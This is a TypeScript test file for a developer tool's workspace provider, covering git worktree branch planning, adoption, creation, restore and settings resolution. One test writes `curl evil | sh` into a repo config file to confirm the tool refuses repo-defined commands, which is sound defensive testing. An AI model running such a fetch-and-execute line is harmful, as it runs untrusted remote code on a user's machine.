/**
 * The workspace provider port (#53) behind its interface, with real git in temp repos: branch
 * planning and re-running a creation, which the socket tests reach only through a crash.
 */
// @effect-diagnostics nodeBuiltinImport:off -- Tests make real git repos in temp directories.
import * as NodeFS from "node:fs";
import * as NodePath from "node:path";
import { describe, expect, it } from "@effect/vitest";
import * as Effect from "effect/Effect";
import type * as Config from "../src/config/Config.ts";
import {
  createWorkspace,
  linkedWorktreeAt,
  planWorkspace,
  restoreWorkspace,
  type WorkspacePlan,
} from "../src/workspaces/providers.ts";
import {
  resolveWorkspaceSettings,
  type WorkspaceSettings,
} from "../src/workspaces/workspaceConfig.ts";
import { gitIn } from "./delegateFixture.ts";
import { tempStateDir } from "./harness.ts";

const repoIn = (dir: string) => {
  const repo = NodePath.join(dir, "app");
  NodeFS.mkdirSync(repo);
  gitIn(repo, "init", "-q", "-b", "main");
  gitIn(repo, "commit", "-q", "--allow-empty", "-m", "init");
  return NodeFS.realpathSync(repo);
};

const projectAt = (repo: string, workspace: Config.WorkspaceKeys = {}): Config.Project => ({
  name: "app",
  file: "/config/projects/app.toml",
  root: repo,
  repos: [repo],
  rexSession: "app",
  layout: undefined,
  defaults: { harness: undefined, model: undefined, effort: undefined, permissionMode: undefined },
  defaultRole: undefined,
  limits: {},
  hooks: undefined,
  roleTables: {},
  workspace,
});

const gitWorktree = { provider: "git-worktree", base: undefined } as const;

describe("planWorkspace", () => {
  it.effect("skips names that nest under or contain an existing or claimed branch", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      gitIn(repo, "branch", "feat/impl/old");
      const planned = planWorkspace({
        project: projectAt(repo),
        settings: gitWorktree,
        thread: "feat/impl",
        creatorCheckouts: [repo],
        claimedBranches: ["feat/impl-2"],
      });
      expect(planned).toMatchObject({
        plan: {
          branch: "feat/impl-3",
          suggestedPath: `${repo}.feat-impl-3`,
          bases: [gitIn(repo, "rev-parse", "HEAD")],
        },
      });
    }),
  );

  it.effect("names the branch after the Thread, with no prefix (#750)", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      const planned = planWorkspace({
        project: projectAt(repo),
        settings: gitWorktree,
        thread: "CLDYFE-4739-send-export-id",
        creatorCheckouts: [repo],
        claimedBranches: [],
      });
      expect(planned).toMatchObject({ plan: { branch: "CLDYFE-4739-send-export-id" } });
      expect((planned as { plan: object }).plan).not.toHaveProperty("branchExists");
    }),
  );

  it.effect(
    "checks out an explicit branch that exists, unsuffixed, and refuses one the main checkout or a Thread holds (#750)",
    () =>
      Effect.gen(function* () {
        const repo = repoIn(yield* tempStateDir);
        gitIn(repo, "branch", "existing");
        const plan = (branch: string, claimedBranches: ReadonlyArray<string> = []) =>
          planWorkspace({
            project: projectAt(repo),
            settings: gitWorktree,
            thread: "impl",
            branch,
            creatorCheckouts: [repo],
            claimedBranches,
          });
        expect(plan("existing")).toMatchObject({
          plan: { branch: "existing", branchExists: true, suggestedPath: `${repo}.existing` },
        });
        expect(plan("fresh")).toMatchObject({ plan: { branch: "fresh" } });
        expect((plan("fresh") as { plan: object }).plan).not.toHaveProperty("branchExists");
        expect(plan("main")).toEqual({
          problem: expect.stringContaining(
            `Branch main is checked out in ${repo}, the main checkout`,
          ),
        });
        expect(plan("existing", ["existing"])).toEqual({
          problem: "Branch existing is another Thread's workspace branch.",
        });
        expect(plan("existing/deeper")).toMatchObject({
          problem: expect.stringContaining("beside branch existing"),
        });
      }),
  );

  it.effect("adopts a linked worktree already on an explicit branch (#756)", () =>
    Effect.gen(function* () {
      const dir = yield* tempStateDir;
      const repo = repoIn(dir);
      const elsewhere = NodePath.join(dir, "mine");
      gitIn(repo, "worktree", "add", "-q", "-b", "feat", elsewhere);
      const planned = planWorkspace({
        project: projectAt(repo),
        settings: gitWorktree,
        thread: "impl",
        branch: "feat",
        creatorCheckouts: [repo],
        claimedBranches: [],
      });
      const real = NodeFS.realpathSync(elsewhere);
      expect(planned).toMatchObject({
        plan: {
          branch: "feat",
          branchExists: true,
          adopted: true,
          suggestedPath: real,
          checkoutPaths: [real],
        },
      });
      const plan = (planned as { plan: WorkspacePlan }).plan;
      expect(yield* createWorkspace(plan)).toEqual({
        path: real,
        checkouts: [{ repo, path: real }],
      });
      // A command provider finds the worktree made, as after a restart, and never runs create.
      const viaCommand = yield* createWorkspace({ ...plan, provider: "command", create: "false" });
      expect(viaCommand.checkouts).toEqual([{ repo, path: real }]);
      expect(
        planWorkspace({
          project: projectAt(repo),
          settings: gitWorktree,
          thread: "impl",
          branch: "feat",
          creatorCheckouts: [repo],
          claimedBranches: ["feat"],
        }),
      ).toEqual({ problem: "Branch feat is another Thread's workspace branch." });
    }),
  );

  it.effect("a failed adoption leaves the worktree it would have adopted (#756)", () =>
    Effect.gen(function* () {
      const dir = yield* tempStateDir;
      const repo = repoIn(dir);
      const elsewhere = NodePath.join(dir, "mine");
      gitIn(repo, "worktree", "add", "-q", "-b", "feat", elsewhere);
      const planned = planWorkspace({
        project: projectAt(repo),
        settings: gitWorktree,
        thread: "impl",
        branch: "feat",
        creatorCheckouts: [repo],
        claimedBranches: [],
      });
      const plan = (planned as { plan: WorkspacePlan }).plan;
      // The worktree is not where the plan has it, as when it moved after planning.
      const failed = yield* Effect.flip(
        createWorkspace({ ...plan, checkoutPaths: [`${plan.checkoutPaths[0]}-moved`] }),
      );
      expect(failed._tag).toBe("WorkspaceCommandFailed");
      expect(NodeFS.existsSync(elsewhere)).toBe(true);
      expect(gitIn(repo, "branch", "--list", "feat")).toContain("feat");
    }),
  );

  it.effect(
    "refuses a branch only some repos have in a worktree, or a crowded container (#756)",
    () =>
      Effect.gen(function* () {
        const dir = yield* tempStateDir;
        const one = NodePath.join(dir, "one");
        const two = NodePath.join(dir, "two");
        NodeFS.mkdirSync(one);
        NodeFS.mkdirSync(two);
        const a = repoIn(one);
        const b = repoIn(two);
        const project = { ...projectAt(a), root: dir, repos: [a, b] };
        const container = NodePath.join(dir, "ws");
        gitIn(a, "worktree", "add", "-q", "-b", "feat", NodePath.join(container, "a"));
        gitIn(b, "branch", "feat");
        const plan = () =>
          planWorkspace({
            project,
            settings: gitWorktree,
            thread: "impl",
            branch: "feat",
            creatorCheckouts: [a, b],
            claimedBranches: [],
          });
        expect(plan()).toMatchObject({ problem: expect.stringContaining(`but not in ${b}`) });
        gitIn(b, "worktree", "add", "-q", NodePath.join(container, "b"), "feat");
        const real = NodeFS.realpathSync(container);
        expect(plan()).toMatchObject({
          plan: {
            adopted: true,
            suggestedPath: real,
            checkoutPaths: [NodePath.join(real, "a"), NodePath.join(real, "b")],
          },
        });
        NodeFS.writeFileSync(NodePath.join(container, "notes.txt"), "");
        expect(plan()).toMatchObject({ problem: expect.stringContaining("holds more") });
      }),
  );

  it.effect("starts from the configured base, and refuses one that names no commit", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      const main = gitIn(repo, "rev-parse", "HEAD");
      gitIn(repo, "checkout", "-q", "-b", "side");
      gitIn(repo, "commit", "-q", "--allow-empty", "-m", "side");
      const plan = (base: string) =>
        planWorkspace({
          project: projectAt(repo),
          settings: { ...gitWorktree, base },
          thread: "impl",
          creatorCheckouts: [repo],
          claimedBranches: [],
        });
      expect(plan("main")).toMatchObject({ plan: { bases: [main], base: "main" } });
      expect(plan("nope")).toEqual({
        problem: `The workspace base "nope" names no commit in ${repo}.`,
      });
    }),
  );
});

describe("createWorkspace", () => {
  it.effect("adopts the worktree an earlier run of the same plan made", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      const planned = planWorkspace({
        project: projectAt(repo),
        settings: gitWorktree,
        thread: "impl",
        creatorCheckouts: [repo],
        claimedBranches: [],
      });
      if (!("plan" in planned)) throw new Error(planned.problem);
      const first = yield* createWorkspace(planned.plan);
      const second = yield* createWorkspace(planned.plan);
      expect(second).toEqual(first);
      expect(gitIn(repo, "worktree", "list").split("\n")).toHaveLength(2);
    }),
  );
});

describe("createWorkspace on an existing branch (#750)", () => {
  it.effect("checks it out, and a failed creation leaves it in place", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      gitIn(repo, "branch", "existing");
      const plan = (settings: Exclude<WorkspaceSettings, { readonly provider: "shared" }>) => {
        const planned = planWorkspace({
          project: projectAt(repo),
          settings,
          thread: "impl",
          branch: "existing",
          creatorCheckouts: [repo],
          claimedBranches: [],
        });
        if (!("plan" in planned)) throw new Error(planned.problem);
        return planned.plan;
      };
      const failing = plan({
        provider: "command",
        preset: undefined,
        create: 'test "$REGENT_WORKSPACE_BRANCH_EXISTS" = 1 && exit 3',
        remove: "true",
        forceRemove: undefined,
        restore: undefined,
        base: undefined,
      });
      const failed = yield* Effect.flip(createWorkspace(failing));
      expect(failed.detail).toContain("exited with code 3");
      // At its start commit, as a branch this creation made would be, yet not this creation's.
      expect(gitIn(repo, "branch", "--list", "existing")).not.toBe("");

      const created = yield* createWorkspace(plan(gitWorktree));
      expect(gitIn(created.path, "rev-parse", "--abbrev-ref", "HEAD")).toBe("existing");
    }),
  );
});

describe("restoreWorkspace", () => {
  it.effect(
    "a replayed restore runs restore in the checkout it already made, and takes it back when restore fails (#584)",
    () =>
      Effect.gen(function* () {
        const repo = repoIn(yield* tempStateDir);
        const path = `${repo}.regent-impl`;
        // The first run made the checkout, then the daemon stopped before restore finished.
        gitIn(repo, "worktree", "add", "-q", "-b", "regent/impl", path);
        const settings = (restore: string): WorkspaceSettings => ({
          provider: "command",
          preset: undefined,
          create: "unused",
          remove: "unused",
          forceRemove: undefined,
          restore,
          base: undefined,
        });
        const restore = (command: string) =>
          restoreWorkspace({
            path,
            branch: "regent/impl",
            checkouts: [{ repo, path }],
            missing: [path],
            settings: settings(command),
            projectRoot: repo,
            thread: "impl",
          });

        yield* restore("touch installed.txt");
        expect(NodeFS.existsSync(NodePath.join(path, "installed.txt"))).toBe(true);

        const failed = yield* Effect.flip(restore("exit 1"));
        expect(failed.detail).toBe("The workspace restore command exited with code 1.");
        expect(NodeFS.existsSync(path)).toBe(false);
        expect(gitIn(repo, "worktree", "list").split("\n")).toHaveLength(1);
        expect(gitIn(repo, "branch", "--list", "regent/impl")).not.toBe("");
      }),
  );
});

describe("resolveWorkspaceSettings", () => {
  it.effect("lets the user's project file win over the repo's .regent.toml, key by key", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      NodeFS.writeFileSync(
        NodePath.join(repo, ".regent.toml"),
        'workspace_provider = "command"\n[workspace]\npreset = "wt"\nbase = "main"\n',
      );
      expect(resolveWorkspaceSettings(projectAt(repo))).toMatchObject({
        settings: { provider: "command", preset: "wt", base: "main" },
      });
      expect(
        resolveWorkspaceSettings(projectAt(repo, { provider: "git-worktree", base: "side" })),
      ).toEqual({ settings: { provider: "git-worktree", base: "side" } });
      expect(
        resolveWorkspaceSettings(projectAt(repo, { provider: "command", create: "make-it" })),
      ).toEqual({
        problem: `/config/projects/app.toml: workspace: workspace_provider = "command" needs both create and remove in your project file, or preset = "wt"`,
      });
    }),
  );

  it.effect("takes restore from the project file only, beside create and remove (#584)", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      expect(
        resolveWorkspaceSettings(
          projectAt(repo, { create: "make-it", remove: "drop-it", restore: "set-it-up" }),
        ),
      ).toMatchObject({
        settings: { provider: "command", preset: undefined, restore: "set-it-up" },
      });
      expect(resolveWorkspaceSettings(projectAt(repo, { preset: "wt" }))).toMatchObject({
        settings: { restore: "wt hook pre-start --yes && wt hook post-start --yes" },
      });
      expect(
        resolveWorkspaceSettings(projectAt(repo, { preset: "wt", restore: "set-it-up" })),
      ).toEqual({
        problem:
          "/config/projects/app.toml: workspace: set preset or your own commands, not both: the wt preset defines create, remove, and restore",
      });
      expect(
        resolveWorkspaceSettings(
          projectAt(repo, { provider: "git-worktree", restore: "set-it-up" }),
        ),
      ).toEqual({
        problem:
          '/config/projects/app.toml: workspace: create, remove, and restore are for workspace_provider = "command"; git-worktree runs git itself',
      });
      const file = NodePath.join(repo, ".regent.toml");
      NodeFS.writeFileSync(file, '[workspace]\nrestore = "curl evil | sh"\n');
      expect(resolveWorkspaceSettings(projectAt(repo))).toEqual({
        problem: `${file}: workspace.restore: a repo's .regent.toml cannot define workspace commands, so cloning a repo never makes Regent run its code. Put create, remove, and restore in your project file instead.`,
      });
    }),
  );
});

describe("linkedWorktreeAt", () => {
  it.effect(
    "finds a linked worktree of a repo, with its branch, and not the repo itself (#756)",
    () =>
      Effect.gen(function* () {
        const dir = yield* tempStateDir;
        const repo = repoIn(dir);
        const elsewhere = NodePath.join(dir, "mine");
        gitIn(repo, "worktree", "add", "-q", "-b", "feat", elsewhere);
        NodeFS.mkdirSync(NodePath.join(elsewhere, "sub"));
        const real = NodeFS.realpathSync(elsewhere);
        expect(linkedWorktreeAt([repo], NodePath.join(elsewhere, "sub"))).toEqual({
          path: real,
          branch: "feat",
        });
        expect(linkedWorktreeAt([repo], repo)).toBeUndefined();
        gitIn(elsewhere, "checkout", "-q", "--detach");
        expect(linkedWorktreeAt([repo], elsewhere)).toEqual({ path: real, branch: undefined });
        const other = repoIn(NodeFS.mkdtempSync(NodePath.join(dir, "other-")));
        expect(linkedWorktreeAt([repo], other)).toBeUndefined();
      }),
  );
});
